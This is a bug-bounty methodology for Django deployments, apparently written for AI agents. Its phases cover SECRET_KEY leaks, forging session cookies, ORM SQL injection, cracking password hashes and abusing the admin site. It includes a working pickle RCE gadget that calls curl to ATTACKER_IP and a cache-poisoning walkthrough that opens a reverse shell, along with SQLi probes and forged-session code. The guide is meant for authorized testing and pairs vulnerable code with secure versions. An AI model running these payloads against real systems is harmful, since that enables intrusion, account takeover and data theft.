---
technology: Django
kind: bug-bounty-methodology
audience: ai-agent
version: 1.1
family: web-platforms
evidence: "9 writeups (see ../internal coverage ledger)"
source: "corpus-mined methodology v1.0 + 2026-12-03 enrichment to the fastapi-bug-bounty standard"
last-refresh: 2026-12-03
provenance: "corpus-mined from 9 writeups in the writeup corpus + upstream-verified: docs.djangoproject.com settings/deployment-checklist pages (DEBUG masking keywords, SECRET_KEY guidance, SECRET_KEY_FALLBACKS), Django security weblog 2019-12-18 + NVD CVE-2019-19844 (version ranges), Django 4.1 deprecation timeline / 5.0 release notes (PickleSerializer), django/views/debug.py. Accessed 2026-11-12. ENRICHMENT 2026-12-03: added where-the-money triage, ORM dictionary-expansion SQLi phase, VULNERABLE/SECURE code pairs, noise/scope discipline, current-year CVE table, coverage closeout, References — verified against Django security weblog posts 2025-09-03 (CVE-2025-57833), 2025-10-01 (CVE-2025-59681/59682), 2025-11-05 (CVE-2025-64458/64459), 2025-12-02 (CVE-2025-13372/64460), 2026-02-03 (CVE-2026-1207/1287/1312, CVE-2025-13473); docs.djangoproject.com ModelForm security note + file-based cache warning. Corrected SECRET_KEY_FALLBACKS gate 4.2+ → 4.1+ (introduced Django 4.1, Aug 2022; confirmed via 4.1.8 release notes referencing the setting). Accessed 2026-12-03."
---

Companion page: [[django|Django overview]] — what the framework is and where you will meet it. Tool reference notes live in the separate tools vault; Appendix A names the relevant tools in prose.

# Django Bug Bounty Methodology

**Scope:** Django deployments of any version — configuration, source disclosure, `SECRET_KEY` forgery chains, the Django ORM database (`auth_user`, `django_session`, `django_admin_log`), the admin site, Django app-server deployment artifacts (`manage.py`, `wsgi.py`), and the application code's own use of the ORM query builder and forms. **Out of scope:** generic Python bugs with no Django dependency; the OAuth protocol itself (this unit covers the Django deployment of it); the database engines (mysql/postgres units).

**Authorization:** presume written permission. Cookie-forgery phases create sessions for accounts that are not yours — treat every forged-cookie test as an account login and confirm the engagement rules cover it. Prefer demonstrating with a benign marker (`{"visited":"pentest"}`) over privileged pivots until impact needs proving. Every technique below is single-request, low-volume, and evidence-oriented; the DoS-class CVEs in the table are named for inventory and version-gating, not for firing at a production target.

## Where the money is (triage priority)

The observed pattern is almost never a Django-core CVE fired blind; it is a secret-management or authorization failure rendered a few different ways, plus one genuinely live current-year code-level class (ORM dictionary-expansion SQLi). Work top-down on a fresh target.

| Priority | Class | Typical Django shape | Typical severity |
|---|---|---|---|
| 1 | Source/config disclosure → `SECRET_KEY` | `settings.py` read via adjacent service, LFI, backup, or on-host foothold | Critical (enables 2–3) |
| 2 | Signed-cookie forgery → RCE | leaked key + `signed_cookies` + `PickleSerializer` (pinned old stacks) | Critical |
| 3 | Signed-cookie forgery → auth bypass | leaked key + `JSONSerializer` → forge `_auth_user_id` | High |
| 4 | ORM dictionary-expansion SQL injection | `**user_dict` into `annotate()/alias()/aggregate()/filter()/order_by()` (CVE cluster 2025–2026) | High–Critical |
| 5 | Database loot → hash cracking | `auth_user` → hashcat 10000/124 → `is_staff`/`is_superuser` | High |
| 6 | Mass assignment via ModelForm | `fields='__all__'`/`exclude` exposes `is_staff`, `is_superuser` | Critical |
| 7 | Admin surface | stock CRUD from cracked/forged staff creds; custom dev-tool extensions (SQL terminal) | High–Critical |
| 8 | FileBasedCache pickle deserialization | world-writable `CACHES` `LOCATION` + local foothold | Critical (local) |
| 9 | Password-reset token forgery / Unicode collision | key + DB read, or CVE-2019-19844 on pre-patch versions | High |
| 10 | OAuth-toolkit app layer | `/o/token/`, self-service client registration, `oauth2_provider_*` tables | Medium–High |
| 11 | Info disclosure / DoS CVEs | `DEBUG=True` traceback oracle; version-gated resource-exhaustion CVEs | Low–Medium |

Phase 1 fingerprints; Phase 2–3 build the source/config map; Phases 4–8 are where payouts come from. Nothing about a Django target is a surprise once you can read its source or database — the names never change.

## Decision tree (one screen)

1. Django confirmed (cookies `/admin/login/?next=/admin/`, `csrftoken`+`sessionid`, `Bad Request (400)` blankpage, wsgi.py in server config) → Phase 2.
2. Any source read → Phase 3 (`settings.py` loot table) → if `SECRET_KEY` + `SESSION_ENGINE=signed_cookies` + `PickleSerializer` → Phase 4 (forgery RCE); if `JSONSerializer` → session-data forgery only.
3. App code reachable (source in scope, or endpoints that echo query structure) → Phase 4c (ORM dictionary-expansion SQLi) and Phase 6b (ModelForm mass assignment).
4. Database access → Phase 5 (`auth_user` hashes, hashcat 10000/124, `is_staff`).
5. Admin reachable + creds → Phase 6 (admin surface, including non-default extensions).
6. Django-as-OAuth-server (`/o/token/`) → Phase 7 (token flow abuse).

## Phase 1 — Fingerprinting

**Precondition:** an in-scope host that answers HTTP. **Goal:** confirm Django and capture the two baseline responses you will diff against later.

```bash
curl -si http://example.com/admin/            # 302 → /admin/login/?next=/admin/ (Django admin)
curl -s http://example.com/ -H 'Host: invalid' # DEBUG=False + empty ALLOWED_HOSTS → plain "Bad Request (400)"
```

Expected tells, in order of strength:

- `302 Location: /admin/login/?next=/admin/` on `/admin/` — near-conclusive for a stock Django admin mount.
- `Set-Cookie: csrftoken=...` on the first response (whatweb reports `Cookies[csrftoken...]`); `Title[Log in | Django site admin]` on the login page.
- A plain-text `Bad Request (400)` body for *every* Host when `DEBUG=False` and `ALLOWED_HOSTS` is empty — distinguishes a broken Django from a dead vhost. If instead you get a full styled traceback page, `DEBUG=True` is shipped to prod: you have the traceback oracle (Phase 3), but note it still masks `KEY`/`SECRET`/`PASS`-named settings.
- Deployment artifacts: project paths in web-server configs — `WSGIScriptAlias / /var/www/<project>/wsgi.py`, `WSGIDaemonProcess <project> python-path=...` (seen in a recovered web-server config); `manage.py` in a directory listing; `python3 manage.py dbshell` in recovered shell history.

Version: rarely on the wire — Django does not stamp it into response headers. Look in source (`django/__init__.py`, `requirements*.txt`, `poetry.lock`, `Pipfile.lock`), pip metadata, or infer the era from `django_migrations` (Phase 5). The version gate matters for every CVE claim below, so pin it before asserting any.

**Evidence to capture:** the verbatim `/admin/` redirect, the `Bad Request (400)` (or traceback) body, and any `Set-Cookie` names. These are your diff baseline and your Django-confirmation proof in the report.

## Phase 2 — Source/config read paths (every observed chain started here)

**Precondition:** any primitive that returns file contents or config. **Goal:** reach `settings.py` (or the Django DB) — once you have it, everything after is deterministic.

| Path | Observed form |
|---|---|
| Adjacent-service config disclosure | Grafana datasource provisioning → MySQL → Django app code + settings |
| Database pivot → app source on disk | `/var/www/<project>/`, `settings.py`, `views.py` (`settings.py` named the app path `/var/www/malscanner/`) |
| Web-server config | Apache `wsgi.py` blocks reveal project paths and daemon users |
| LFI/arbitrary-read in the app itself | any read primitive → `manage.py`-adjacent tree |
| On-host project directories | readable after foothold — grep for `SECRET_KEY`, `settings`, `manage.py` |

Decision point: a `DEBUG=True` traceback page gives you file layout, `INSTALLED_APPS`, middleware, and the SQL query log *without* the key — enough to plan Phase 4c (which ORM methods the app calls) but not to forge. A readable `settings.py` or an environment dump (`/proc/<pid>/environ` after foothold, a leaked `.env`) gives you the key itself. Grep priority once you have a tree: `SECRET_KEY`, `SECRET_KEY_FALLBACKS`, `SESSION_ENGINE`, `SESSION_SERIALIZER`, `DATABASES`, `CACHES`.

**Evidence to capture:** the exact read primitive and the path read; redact the key value in the report (prove you retrieved it by length/prefix, don't paste the secret in full unless the program requires it).

## Phase 3 — settings.py loot table

Read it in this order:

- `SECRET_KEY` (and `SECRET_KEY_FALLBACKS` on 4.1+ — old keys stay valid for signature *verification* until removed, so a rotated-but-not-purged key still forges) → forgery prerequisite.
- `SESSION_ENGINE` — `signed_cookies` means sessions live client-side, forgeable with the key; `cache`/`filebased`/`db` means server-side (see Phase 4b/4d for the file-based cache variant).
- `SESSION_SERIALIZER` — `PickleSerializer` (removed in 5.0, deprecated 4.1) converts key leak to RCE; `JSONSerializer` (the default since 1.6) only to session-data forgery.
- `DEBUG` — if `True`, you already have the traceback oracle; note the 500 page still masks any setting whose name contains `API`, `KEY`, `PASS`, `SECRET`, `SIGNATURE`, or `TOKEN` (partial, case-insensitive matches) as asterisks. It still leaks the full traceback with locals, `INSTALLED_APPS`, middleware, filesystem paths, `INTERNAL_IPS`, and the SQL query log.
- Databases block (`ENGINE`, `HOST`, credentials), `CACHES` (`LOCATION` — observed: `/var/tmp/django_cache`), `INSTALLED_APPS` (third-party surface — a `oauth2_provider` or `rest_framework` entry redirects you to Phase 7/4c), custom app settings.

**Decision point — do not report "SECRET_KEY leaked = critical" flat.** The impact ceiling is set by `SESSION_SERIALIZER` and `SESSION_ENGINE` together: `PickleSerializer` + `signed_cookies` → RCE (Phase 4a); anything else → session-data forgery / auth bypass (Phase 4a downgrade). The serializer setting must appear in your evidence before the RCE claim.

## Phase 4 — SECRET_KEY forgery chains

**4a. Signed-cookie session forgery → pickle RCE** (observed: two engagements, identical chain three years apart):

```python
import django.core.signing
from django.contrib.sessions.serializers import PickleSerializer

class PickleRce:
    def __reduce__(self):
        return (__import__('os').system, ('curl http://ATTACKER_IP/proof',))

cookie = django.core.signing.dumps(
    PickleRce(),
    key=SECRET_KEY,
    serializer=PickleSerializer,
    salt='django.contrib.sessions.backends.signed_cookies')
# send as the sessionid cookie; any authenticated view unpickles it
```

The `salt` string is fixed — `'django.contrib.sessions.backends.signed_cookies'`. Version-gate: the gadget works where `PickleSerializer` is selected AND the pickle executes in the request path (observed boxes ran ≤3.x-era stacks). On JSON-serializer targets, downgrade to session-data forgery — dump a plain dict and bypass auth, no RCE:

```python
# JSON-serializer downgrade: forge an authenticated session, no pickle
import django.core.signing
from django.contrib.sessions.serializers import JSONSerializer
cookie = django.core.signing.dumps(
    {'_auth_user_id': '1',
     '_auth_user_backend': 'django.contrib.auth.backends.ModelBackend',
     '_auth_user_hash': ''},   # hash check is version-dependent; test id=1 (first superuser) first
    key=SECRET_KEY, serializer=JSONSerializer,
    salt='django.contrib.sessions.backends.signed_cookies')
```

**Evidence to capture:** the forged cookie value, the request that replayed it, and the authenticated response proving the session was accepted (a username in the page, a 200 on a staff-only view). Treat this as an account login — one forged session, one benign marker, not a sweep of user ids.

**4b. FileBasedCache poisoning** (field-observed) — `CACHES` with `'BACKEND': 'django.core.cache.backends.filebased.FileBasedCache'` and a shared/writable `LOCATION` (observed mode 0777): cache values are serialized blobs (`<md5>.djcache` files); a local user who can write the directory can poison entries (session/user data or deserialization on load). Check `ls -la` on the cache path. Precondition for 4d.

**4c. Password-reset token forgery [upstream, not observed in the field]** — reset tokens are HMACs over `SECRET_KEY`-derived key + user fields (`pk`, `last_login`, password hash, timestamp). With the key AND a database read you can mint valid tokens offline and reset any account without email access. For <1.11.27 / 2.2.x <2.2.9 / 3.0 <3.0.1 (CVE-2019-19844) you do not need the key at all: submit a Unicode-case-collision email (e.g. Turkish dotless-i forms) to `/password_reset/` and the pre-patch code sends the real account's token to your address. Fixed versions send the token only to the address on record. Version-gate from source/pip metadata before claiming it.

**4d. FileBasedCache pickle deserialization → RCE (world-writable cache dir)** — Phase 4b's precondition weaponized end-to-end. Django's file-based cache pickles everything it stores; the docs warn verbatim that an attacker who gains access to a cache file "can not only falsify HTML content, which your site will trust, but also remotely execute arbitrary code, as the data is serialized using pickle". Entries land as `<32-hex>.djcache` files (MD5 of the cache key); on disk the layout is a pickled expiry timestamp followed by the zlib-compressed pickle of the value (`django/core/cache/backends/filebased.py`), and *both* are unpickled on read — the first `pickle.load` that touches a planted file already executes it.

```bash
# 1. Precondition: a cache directory your current shell user can write (0777 shared dir)
ls -ld /var/tmp/django_cache
# drwxrwxrwx 2 appuser www-data 4096 ... django_cache

# 2. Prime the cache — request a cached view, then take the new filename
curl -s http://198.51.100.10/explore >/dev/null; ls -l /var/tmp/django_cache/
# -rw------- 1 appuser www-data 2776 ... 90dbab8f3b1e54369abdeb4ba1efc106.djcache

# 3. Forge the entry: __reduce__ payload in place of the cached object
python3 - <<'EOF'
import pickle, subprocess
class EvilPickle:
    def __reduce__(self):
        return (subprocess.Popen, (["/bin/bash", "-c",
            "bash -i >& /dev/tcp/ATTACKER_IP/9001 0>&1"],))
open('/tmp/90dbab8f3b1e54369abdeb4ba1efc106.djcache', 'wb').write(pickle.dumps(EvilPickle()))
EOF

# 4. Drop it in (entry files are 0600 appuser-owned — mv prompts to override)
mv /tmp/90dbab8f3b1e54369abdeb4ba1efc106.djcache /var/tmp/django_cache/
# mv: replace '...djcache', overriding mode 0600 (rw-------)? y

# 5. Trigger: reload the cached URL — the web app's process unpickles it
nc -lvnp 9001 &
curl -s http://198.51.100.10/explore >/dev/null
# connect from the target → appuser@target:/var/www/project$ id
# uid=…(appuser) gid=…(www-data) groups=…(www-data)
```

Notes: deserialization runs as the **web application's user**, not the
cache-dir owner — the payoff is lateral movement to that account (app source,
backups, database credentials it can read), then continue up. Priming the
cache and copying the created filename sidesteps key→filename computation
entirely and adapts to whatever on-disk layout the target's Django version
writes (newer releases zlib-compress the value behind the pickled expiry
header; mirror the layout you observed when forging).

## Phase 4c — ORM dictionary-expansion SQL injection (current-year live class)

**Precondition:** app source in scope, OR an endpoint whose query parameters visibly map onto ORM query structure (sort keys, aggregate names, filter dict keys). **Goal:** reach the SQL builder through an attacker-controlled dictionary key, not a value.

Across Sep 2025–Feb 2026, Django patched a cluster of SQL-injection advisories that all share one root cause: **column-alias and connector names built from a caller-supplied dictionary expanded with `**` into QuerySet methods.** Django's own fix tightened alias escaping, so a *patched* core is not injectable through these paths — but the exploitable application pattern is independent of the patch: any view that does `Model.objects.annotate(**request_data)` (or `filter`, `alias`, `aggregate`, `order_by`, `extra`, `values`) with user-controlled *keys* is a candidate, and on an unpatched Django it is directly injectable even with perfectly valid-looking input.

The affected methods and the dict position (verified against the advisories):

| CVE (2025–2026) | Method(s) | Injected via | Fixed in |
|---|---|---|---|
| CVE-2025-57833 | `annotate()`, `alias()` | `**kwargs` → `FilteredRelation` column aliases | 5.2.6 / 5.1.12 / 4.2.24 |
| CVE-2025-59681 | `annotate()`, `alias()`, `aggregate()`, `extra()` | `**kwargs` column aliases (MySQL/MariaDB) | 5.2.7 / 5.1.13 / 4.2.25 |
| CVE-2025-64459 | `filter()`, `exclude()`, `get()`, `Q()` | `**kwargs` as the `_connector` argument | 5.2.8 / 5.1.14 / 4.2.26 |
| CVE-2025-13372 | `annotate()`, `alias()` | `FilteredRelation` aliases (PostgreSQL) | 5.2.9 / 5.1.15 / 4.2.27 |
| CVE-2026-1287 | `annotate()`, `aggregate()`, `extra()`, `values()`, `values_list()`, `alias()` | `**kwargs` aliases containing control characters | 6.0.2 / 5.2.11 / 4.2.28 |
| CVE-2026-1312 | `order_by()` + `FilteredRelation` | aliases containing periods | 6.0.2 / 5.2.11 / 4.2.28 |
| CVE-2026-1207 | GIS raster lookups (PostGIS only) | untrusted band index | 6.0.2 / 5.2.11 / 4.2.28 |

```python
# VULNERABLE — user controls the KEYS of a dict expanded into the ORM
def report(request):
    # e.g. {"total; DROP ...": "amount"} parsed from JSON body or query string
    aggs = json.loads(request.body)          # attacker owns both keys and values
    rows = Invoice.objects.aggregate(**aggs) # key becomes a column alias → into SQL
    return JsonResponse(rows)

# SECURE — user picks from a developer-owned allowlist; no user string becomes a name
ALLOWED = {"total": Sum("line_items__amount"), "count": Count("line_items")}
def report(request):
    picked = [k for k in request.GET.getlist("agg") if k in ALLOWED]
    rows = Invoice.objects.aggregate(**{k: ALLOWED[k] for k in picked})
    return JsonResponse(rows)
```

The same `_connector` lesson for filters: never do `Q(**user_dict)` or `.filter(**user_dict)` where `user_dict` can carry a `_connector` key. The internal-kwarg leak (`_connector`, `_negated`) is the tell — any `**` expansion of outside data into `Q`/`filter` is reportable on its own even before you demonstrate injection.

**How to probe (single request, low volume):**

```bash
# A sort/aggregate endpoint that echoes column names → test an alias break
curl -s 'http://example.com/api/report?agg=total' -o base.json
curl -s 'http://example.com/api/report?agg=total%22)%2CCount(%22id%22)%20AS%20x--' -o inj.json
diff base.json inj.json     # structural change / extra column / DB error = candidate
# A filter endpoint taking a JSON object → smuggle the internal connector kwarg
curl -s http://example.com/api/search -H 'Content-Type: application/json' \
  -d '{"status":"open","_connector":"OR"}'   # behavior change vs AND-only = _connector reaches Q()
```

**Decision point:** a DB syntax-error string (`column ... does not exist`, `near "...": syntax error`) or a result set that changed *structurally* (new columns, rows the filter should have excluded) confirms the key reached the builder. If the target's Django is patched to the fixed release above, the core escapes the alias — pivot to whether the app itself does unsafe string building (`extra(select={user_key: ...})`, `.raw()` with an f-string, `RawSQL`).

**Evidence to capture:** the baseline response, the single injected request, and the diff or error — enough to show the key (not a value) altered the SQL. Do not run column-enumeration sweeps; one request that proves structure control is the report.

## Phase 5 — Database loot

```sql
SELECT username, email, is_staff, is_superuser, password FROM auth_user;
SELECT * FROM django_session LIMIT 5;
SELECT user_id, action_time, object_repr FROM django_admin_log ORDER BY action_time DESC LIMIT 20;
SELECT app, name FROM django_migrations ORDER BY applied;   -- app list + Django-era fingerprint
```

- Hash formats: `pbkdf2_sha256$<iterations>$<salt>$<b64>` → hashcat `-m 10000`; legacy `sha1$<salt>$<hash>` → `-m 124`. Both were cracked in the field; PBKDF2 iterations grow with Django versions (one engagement skipped cracking PBKDF2 as too expensive — weigh `is_staff`/`is_superuser` value before burning GPU time). Crack the superuser row first; its flags in the same row tell you which crack matters.
- `django_session` rows: base64 session blobs — past session data (user ids, role flags) leaks what the app trusts; with `signed_cookies` engine this table is absent (sessions are on clients).
- `django_admin_log`: admin actions = recon of privileged users and what they touch.
- `django_migrations`: the exact app list and Django-era fingerprint when source is unavailable — reconcile it against the CVE table to decide whether Phase 4c's core paths are patched.

**Evidence to capture:** a cracked hash for exactly one account (ideally the one you will use), its `is_staff`/`is_superuser` flags, and the login it enables. Do not exfiltrate the whole `auth_user` table into the report — count rows, sample the target account, redact the rest.

## Phase 6 — Admin surface

- Stock admin: `/admin/login/` — creds from Phase 5 (`is_staff=1`), forged cookie from 4a (`_auth_user_id` of a staff user). Post-auth: model CRUD, raw-id widgets (IDOR-ish enumeration of related objects), saved model history. Do **not** brute-force `/admin/login/` at volume — it is noisy, triggers lockouts/alerts, and the forged-cookie or cracked-hash path is both quieter and higher-confidence.
- **Non-default admin extensions are the jackpot**: one observed deployment had a "Development Tools" section shipped in the admin panel with a **SQL Terminal** — one click from staff login to arbitrary SQL. Enumerate every admin section against what stock Django ships (`django.contrib.admin` adds only app/model groups and site actions). Report such a terminal as authenticated-RCE-equivalent with the required role named.

### Phase 6b — Mass assignment via ModelForm / serializer

Django's own ModelForm mass-assigns every listed field. The failure mode is a form (or DRF `ModelSerializer`) whose field set is drawn with `fields = '__all__'` or `exclude = (...)` on a model that carries privilege flags — a regular user can then POST `is_staff`/`is_superuser`/`groups` and the form writes them.

```python
# VULNERABLE — '__all__' pulls in is_staff/is_superuser; any POST can set them
class ProfileForm(forms.ModelForm):
    class Meta:
        model = User
        fields = '__all__'      # includes is_staff, is_superuser, user_permissions

# SECURE — explicit allowlist of user-editable fields only
class ProfileForm(forms.ModelForm):
    class Meta:
        model = User
        fields = ('first_name', 'last_name', 'email')
```

Probe by adding `is_staff=on`/`is_superuser=on` (or `"is_superuser": true` for DRF JSON) to an otherwise-valid profile-update POST and re-reading the account. **Evidence:** the request with the extra field and the subsequent response/row showing the flag flipped. A 200 with the privilege changed is Critical; the field silently ignored is the secure outcome.

## Phase 7 — Django-as-OAuth-server (app layer)

Where the target runs django-oauth-toolkit (field-observed: separate authorization vhost on :8000): enumerate `/o/authorize/`, `/o/token/`, `/o/applications/`; the flows are standard OAuth2 but Django-specific loot is the `oauth2_provider_*` tables and the admin registration form (self-service client registration = client-id issuance). Token requests: `grant_type=authorization_code&client_id=<id>&client_secret=<secret>` against `/o/token/`. Treat `/o/applications/` self-registration as a client-id oracle, and check whether a confidential client's `client_secret` is stored recoverably (older toolkit versions hashed inconsistently).

## Noise and scope discipline (what NOT to do at volume)

- **One forged session, not a sweep.** Each forged `sessionid` is an account login; forging a range of `_auth_user_id` values is mass account access. Prove with id=1 (first superuser) or a benign marker and stop.
- **No `/admin/login/` brute force.** Lockouts, alerting, and account-flood noise for no gain over the forged-cookie/cracked-hash paths.
- **ORM SQLi: prove structure, don't enumerate.** A single request showing a key reached the builder is the finding. Column/table enumeration sweeps are high-volume and rarely needed to establish severity.
- **Do not fire the DoS CVEs at production.** The 2025–2026 resource-exhaustion advisories (`strip_tags`, `Truncator`, `wrap`, redirect NFKC-on-Windows, XML serializer, ASGI repeated headers) are for inventory and version-gating. Confirm the version from source/metadata and report the exposure; only send a crafted request with explicit, monitored authorization, and never in parallel.
- **FileBasedCache RCE is a local-foothold technique.** It needs a shell that can write the cache dir — it is lateral movement, not a remote probe. Don't describe it as remotely exploitable.
- **Redact secrets and loot.** Prove `SECRET_KEY` retrieval by prefix/length; sample one `auth_user` row; clean up any test account or forged session you created.

## Verified CVE quick table (weighted to current year)

Techniques, not archaeology: the live class is the 2025–2026 ORM dictionary-expansion SQLi cluster (Phase 4c). The rows below are version gates — pin the target's Django from source/`django_migrations` before asserting any.

| CVE | Class | Technique / trigger | Fixed in |
|---|---|---|---|
| CVE-2025-57833 | SQLi (high) | `**kwargs` → `FilteredRelation` aliases in `annotate()`/`alias()` | 5.2.6 / 5.1.12 / 4.2.24 |
| CVE-2025-59681 | SQLi (high) | `**kwargs` column aliases in `annotate/alias/aggregate/extra`, MySQL/MariaDB | 5.2.7 / 5.1.13 / 4.2.25 |
| CVE-2025-59682 | Path traversal (low) | `archive.extract()` partial traversal via `startapp/startproject --template` | 5.2.7 / 5.1.13 / 4.2.25 |
| CVE-2025-64459 | SQLi (high) | `_connector` kwarg via dict expansion into `filter/exclude/get`/`Q()` | 5.2.8 / 5.1.14 / 4.2.26 |
| CVE-2025-13372 | SQLi | `FilteredRelation` aliases on PostgreSQL | 5.2.9 / 5.1.15 / 4.2.27 |
| CVE-2026-1287 | SQLi (high) | control-char column aliases via `**kwargs` (`annotate/aggregate/extra/values/values_list/alias`) | 6.0.2 / 5.2.11 / 4.2.28 |
| CVE-2026-1312 | SQLi (high) | `order_by()` + `FilteredRelation` aliases containing periods | 6.0.2 / 5.2.11 / 4.2.28 |
| CVE-2026-1207 | SQLi (high) | PostGIS raster lookup, untrusted band index | 6.0.2 / 5.2.11 / 4.2.28 |
| CVE-2025-13473 | User enumeration (low) | timing side channel in the mod_wsgi auth handler | 6.0.2 / 5.2.11 / 4.2.28 |
| CVE-2019-19844 | Account takeover | pre-patch password-reset Unicode email collision — key-free (older; context only) | 1.11.27 / 2.2.9 / 3.0.1 |

DoS cluster (inventory/version-gate only, do not fire at prod): CVE-2025-26699 (`utils.text.wrap`), CVE-2025-27556 (LoginView/LogoutView/`set_language`, Windows NFKC), CVE-2025-32873 (`strip_tags`), CVE-2025-64458 (redirect NFKC on Windows), CVE-2025-64460 (XML serializer), CVE-2025-14550 (repeated headers under ASGI), CVE-2026-1285 (`Truncator` HTML methods). All fixed in the same releases as the injection rows for their month.

## Coverage closeout — falsifiable claims

Frame coverage as claims you tried to *disprove* and could not. For each, record the method, the payload, the result, and the boundary you did not cross.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| Source/config disclosure yields `SECRET_KEY` | every read path masks or omits the key; `DEBUG` page cleanses `KEY/SECRET/...`-named settings |
| A leaked key forges an accepted session | `JSONSerializer` + modern hash check rejects the forged `sessionid`; no `PickleSerializer` present → RCE claim is unsupported |
| A user-controlled dict key reaches the SQL builder | every `annotate/alias/aggregate/filter/order_by` call expands a developer-owned allowlist, never outside data; core is patched to the fixed release AND the app does no `extra`/`.raw()`/`RawSQL` string building |
| A regular user can set `is_staff`/`is_superuser` | no ModelForm/serializer exposes privilege fields (`fields='__all__'`/`exclude`); extra fields are ignored |
| `auth_user` hashes are crackable to a privileged login | PBKDF2 iterations + password strength defeat the crack within the budget you were authorized to spend |
| A writable cache dir yields code execution | `CACHES` is not file-based, or the `LOCATION` is not writable by any foothold account |
| The target's Django is injectable via the 2025–26 ORM cluster | `django_migrations`/source pins a version at or past the fixed release for every row |

The one claim you can rarely close from outside: whether app code does unsafe ORM string building (`extra`, `.raw()`, `RawSQL`) on paths you cannot reach. Name it as a source-review requirement, not a property you proved absent.

## Disclosure notes

- Never report "SECRET_KEY leaked = critical" flat: on `JSONSerializer` + server-side sessions the impact is often only session-data forgery; the RCE claim needs the serializer setting in evidence.
- Version-gate every CVE claim (verify the target's Django via source/`django_migrations`/pip metadata, not assumption) — the 2025–2026 ORM cluster is only exploitable through core where the version predates the fixed release in the table.
- For ORM dictionary-expansion SQLi, lead with the *application pattern* (`**user_dict` into a query builder) even on patched cores — the core patch escapes aliases but the app's own `extra`/`.raw()` use is independent.
- State whether the debug-page masking applied: a 500 page showing plaintext `SECRET_KEY` means an ancient Django — that version fact belongs in the report.
- Admin SQL-terminal extensions: report as authenticated-RCE-equivalent with the required role named.

## Appendix A — Tool mapping (prose)

- **curl** — fingerprinting, admin probing, forged-cookie replay, single-request ORM-SQLi and mass-assignment probes.
- **hashcat** — `-m 10000` Django PBKDF2-SHA256, `-m 124` Django SHA-1 (field-confirmed modes).
- **sqlite3 / mysql / psql clients** — ORM table dumps (`auth_user`, `django_session`, `django_admin_log`, `django_migrations`).
- **python3 + django.core.signing** — the forgery primitive itself; run in a venv with the target's Django version for byte-identical signing.
- **Burp Suite** — admin extension enumeration, OAuth flow capture, response diffing for the ORM-SQLi structure check.
- **pip-audit / osv-scanner** — turn the CVE table into an automated check against a lockfile when the repo is in scope.

## References

- Django security archive — https://docs.djangoproject.com/en/dev/releases/security/
- Django security releases 2025-09-03 (CVE-2025-57833, FilteredRelation alias SQLi) — https://www.djangoproject.com/weblog/2025/sep/3/security-releases/
- Django security releases 2025-10-01 (CVE-2025-59681 annotate/alias/aggregate/extra SQLi; CVE-2025-59682 archive.extract traversal) — https://www.djangoproject.com/weblog/2025/oct/01/security-releases/
- Django security releases 2025-11-05 (CVE-2025-64459 `_connector` SQLi; CVE-2025-64458 redirect DoS) — https://www.djangoproject.com/weblog/2025/nov/05/security-releases/
- Django security releases 2025-12-02 (CVE-2025-13372 FilteredRelation PostgreSQL SQLi; CVE-2025-64460 XML serializer DoS) — https://www.djangoproject.com/weblog/2025/dec/02/security-releases
- Django security releases 2026-02-03 (CVE-2026-1207 PostGIS raster SQLi; CVE-2026-1287 control-char alias SQLi; CVE-2026-1312 order_by+FilteredRelation SQLi; CVE-2025-13473 mod_wsgi user enumeration) — https://djangoproject.com/weblog/2026/feb/03/security-releases
- Django 5.2.11 release notes — https://docs.djangoproject.com/en/6.1/releases/5.2.11/
- Django security weblog 2019-12-18 + NVD CVE-2019-19844 (password-reset Unicode collision) — https://nvd.nist.gov/vuln/detail/CVE-2019-19844
- Django docs: ModelForm `fields`/`exclude` security note — https://docs.djangoproject.com/en/stable/topics/forms/modelforms/
- Django docs: file-based cache pickle warning — https://docs.djangoproject.com/en/stable/topics/cache/
- Django docs: settings reference (DEBUG masking, SECRET_KEY, SECRET_KEY_FALLBACKS) — https://docs.djangoproject.com/en/stable/ref/settings/
- Django 5.0 release notes (PickleSerializer removal) — https://docs.djangoproject.com/en/stable/releases/5.0/
